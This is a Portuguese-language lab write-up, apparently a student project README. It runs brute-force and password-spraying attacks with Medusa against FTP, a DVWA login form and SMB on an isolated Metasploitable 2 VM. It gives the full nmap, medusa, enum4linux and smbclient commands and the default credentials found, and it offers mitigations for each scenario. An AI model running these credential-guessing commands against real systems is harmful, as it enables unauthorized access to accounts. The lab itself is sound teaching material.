# Lab de Pentest: Força Bruta com Medusa (Kali Linux + Metasploitable 2 + DVWA)

Laboratório prático de segurança ofensiva, montado em VirtualBox com rede
isolada (Host-only), simulando três cenários de ataque de força bruta
contra serviços e aplicações propositalmente vulneráveis. O projeto inclui
reconhecimento, execução dos ataques, validação do acesso obtido e
recomendações de mitigação para cada cenário.

## Objetivo

Implementar, documentar e compartilhar um projeto prático utilizando Kali
Linux e a ferramenta Medusa, em conjunto com ambientes vulneráveis
(Metasploitable 2 e DVWA), para simular cenários de ataque de força bruta
e exercitar medidas de prevenção.

## Ambiente de testes

| VM | Função | IP |
|---|---|---|
| Kali Linux (usuário `lxavier`) | Máquina atacante | `192.168.56.101` |
| Metasploitable 2 | Alvo vulnerável (FTP, SMB, DVWA) | `192.168.56.102` |

- Ambas as VMs configuradas apenas com **Adapter 1 em modo Host-only**
  (VirtualBox Host-Only Ethernet Adapter), sem pastas compartilhadas,
  clipboard, drag-and-drop, USB ou porta serial habilitados.
- Conectividade validada com `ping` entre as VMs antes de iniciar.

## Cenário 1 — Força bruta em FTP (vsftpd)

### Reconhecimento

```bash
nmap -sV 192.168.56.102
```

![Reconhecimento do serviço FTP](images/nmap_IP.png)

### Ataque com Medusa

```bash
medusa -h 192.168.56.102 -U usuarios.txt -P passwords.txt -M ftp -t 4
```

![Execução do Medusa contra o FTP](images/applying_medusa.png)

### Validação do acesso

```bash
ftp 192.168.56.102
```

![Login FTP validado com a credencial encontrada](images/validating_ftp_access.png)

### Resultado

- Credencial encontrada: `msfadmin:msfadmin`.
- Tempo aproximado de execução: *~5 segundos*

### Mitigação recomendada

- Desabilitar login anônimo e remover usuários padrão de teste.
- Implementar bloqueio de conta após N tentativas falhas.
- Substituir FTP por SFTP/FTPS com autenticação baseada em certificados.
- Monitorar e alertar sobre múltiplas tentativas de login falhas.

## Cenário 2 — Automação de tentativas em formulário web (DVWA)

### Reconhecimento do formulário

Identificação dos campos do formulário de login (`username`, `password`,
`Login`) via DevTools do navegador (F12 > Network).

![Inspeção do formulário de login do DVWA](images/accessing_DVWA_loginfailed.png)

### Ataque

Com Medusa (módulo `web-form`):

```bash
medusa -h 192.168.56.102 -U smb_users.txt -P passwords_spray.txt \
  -M web-form \
  -m FORM:"/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:F=Login failed" \
  -T 4
```

![Execução do ataque contra o formulário do DVWA](images/bruteforcing_webforms.png)

### Validação

![Login no DVWA com a credencial encontrada](images/Logged_to_DVWA.png)

### Resultado

- Credencial encontrada: `admin:password`
- Nível de segurança do DVWA testado: *(High, sem captura de token CSRF)*

### Mitigação recomendada

- Implementar CAPTCHA após algumas tentativas falhas.
- Rate limiting por IP/usuário.
- Bloqueio temporário de conta após tentativas consecutivas.
- Autenticação multifator (MFA).

## Cenário 3 — Password spraying em SMB com enumeração de usuários

### Enumeração de usuários

```bash
enum4linux -U 192.168.56.102
```

![Enumeração de usuários via SMB](images/enum4_output(3).png)

### Password spraying

Diferente do brute force tradicional (muitas senhas por usuário), o
password spraying testa poucas senhas comuns contra muitos usuários,
reduzindo o risco de bloqueio de conta:

```bash
medusa -h 192.168.56.102 -U smb_users.txt -P passwords_spray.txt -M smbnt -t 2 -T 50
```

![Execução do password spraying contra o SMB](images/smb_accountfound.png)

### Validação

```bash
smbclient -L 192.168.56.102 -U msfadmin%msfadmin
```

![Acesso validado via SMB](images/loggedin_smb.png)

### Resultado

- Credencial encontrada: `msfadmin:msfadmin`

### Mitigação recomendada

- Política de bloqueio de conta com janela de observação.
- Desabilitar SMBv1 e enumeração anônima.
- Monitoramento de eventos de autenticação (SIEM) para detectar padrões de
  spraying (muitos usuários, poucas senhas, curto intervalo entre tentativas).
- Políticas de senha forte combinadas com MFA quando possível.

## Conclusão

Este laboratório permitiu exercitar, de forma controlada e isolada, os
principais vetores de ataque de força bruta (FTP, formulário web e SMB),
reforçando tanto a perspectiva ofensiva (reconhecimento com Nmap e uso do
Medusa) quanto a defensiva (políticas de bloqueio, MFA, monitoramento e
hardening de serviços). O exercício contribuiu para consolidar
conhecimentos práticos em segurança de redes, complementando a atuação
em suporte técnico com uma base mais sólida em testes de intrusão.

## Licença e uso responsável

Este material é fornecido apenas para fins educacionais em ambiente de
laboratório controlado. O autor não se responsabiliza pelo uso indevido
das técnicas aqui descritas.
